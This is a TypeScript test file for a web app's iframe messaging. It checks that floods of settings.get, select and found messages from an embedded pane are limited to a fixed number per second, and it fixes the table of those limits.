test("settings.get is answered twenty times a second, and twenty refusals a second are answered; the rest get nothing (issue 39)", () => {
  // each was answered as often as the pane sent it: 10,000 settings.get in one go were
  // 10,000 replies with all of the pane's settings (64 KB each when full). An error for
  // each refused one would be 10,000 messages too
  vi.useFakeTimers();
  try {
    vi.setSystemTime(new Date("2026-12-23T10:00:00Z"));
    const { got, say, iframe } = board(info());
    say({ type: "settings.set", req: 0, key: "color", value: "red" });
    const before = got.length;
    act(() => {
      for (let i = 1; i <= 10_000; i += 1)
        window.dispatchEvent(
          new MessageEvent("message", {
            data: { ccvista: 1, type: "settings.get", req: i },
            source: iframe.contentWindow,
          }),
        );
    });
    const replies = got.slice(before);
    expect(replies.length).toBeLessThanOrEqual(100); // the reviewer's bound
    expect(replies.filter((m) => !m.error).map((m) => m.req)).toEqual(
      Array.from({ length: 20 }, (_, i) => i + 1),
    );
    expect(replies.filter((m) => m.error).map((m) => m.req)).toEqual(
      Array.from({ length: 20 }, (_, i) => i + 21),
    );
    expect(replies[20]).toMatchObject({
      req: 21,
      error: "too many settings.get in one second (20 at most)",
      limit: "settings.get",
    });
    // the same second: neither an answer nor an error
    vi.setSystemTime(new Date("2026-12-23T10:00:00.999Z"));
    say({ type: "settings.get", req: 10_001 });
    expect(got.length).toBe(before + 40);
    // the next second it is answered again
    vi.setSystemTime(new Date("2026-12-23T10:00:01Z"));
    say({ type: "settings.get", req: 10_002, key: "color" });
    expect(last(got, "reply")).toMatchObject({ req: 10_002, value: "red" });
  } finally {
    vi.useRealTimers();
  }
});

test("select and found are taken fifty times a second each; a further one is left out (issue 39)", () => {
  // 10,000 select in one go were 10,000 changes of the board's selection, each a frame
  // to the server and to every board on the session
  vi.useFakeTimers();
  try {
    vi.setSystemTime(new Date("2026-12-23T10:00:00Z"));
    const { sent, got, say, iframe } = board(info());
    say({ type: "hello" });
    act(() => useUi.setState({ filters: { "": "x" }, filterOpen: "" }));
    sent.length = 0;
    const before = got.filter((m) => m.type === "reply").length;
    const many = (m: (i: number) => Record<string, unknown>) =>
      act(() => {
        for (let i = 1; i <= 10_000; i += 1)
          window.dispatchEvent(
            new MessageEvent("message", {
              data: { ccvista: 1, ...m(i) },
              source: iframe.contentWindow,
            }),
          );
      });
    many((i) => ({ type: "select", sel: { turn: i } }));
    const selected = () =>
      sent.filter((f) => f.type === "select").map((f) => f.turn);
    expect(selected()).toEqual(Array.from({ length: 50 }, (_, i) => i + 1));
    many((i) => ({ type: "found", found: { index: -1, total: i } }));
    const matches = () =>
      document.querySelector('[aria-label="matches"]')?.textContent;
    expect(matches()).toBe("50 matches");
    // neither has a `req`: nothing is answered
    expect(got.filter((m) => m.type === "reply").length).toBe(before);
    // the next second both are taken again
    vi.setSystemTime(new Date("2026-12-23T10:00:01Z"));
    say({ type: "select", sel: { turn: 2 } });
    say({ type: "found", found: { index: -1, total: 7 } });
    expect(selected().length).toBe(51);
    expect(matches()).toBe("7 matches");
  } finally {
    vi.useRealTimers();
  }
});

test("what one frame may ask is one table (issue 39)", () => {
  // docs/USER_PANES.md and the SDK's comments repeat these numbers: change them there too
  expect(LIMITS).toEqual({
    hello: { perSecond: 2 },
    select: { perSecond: 50, chars: 4096 },
    found: { perSecond: 50 },
    copy: { perSecond: 3, chars: 1024 * 1024 },
    history: { open: 4 },
    query: { open: 4, waitMs: 30_000 },
    "settings.get": { perSecond: 20 },
    "settings.set": { perSecond: 10, bytes: 64 * 1024 },
    errors: { perSecond: 20 },
  });
});
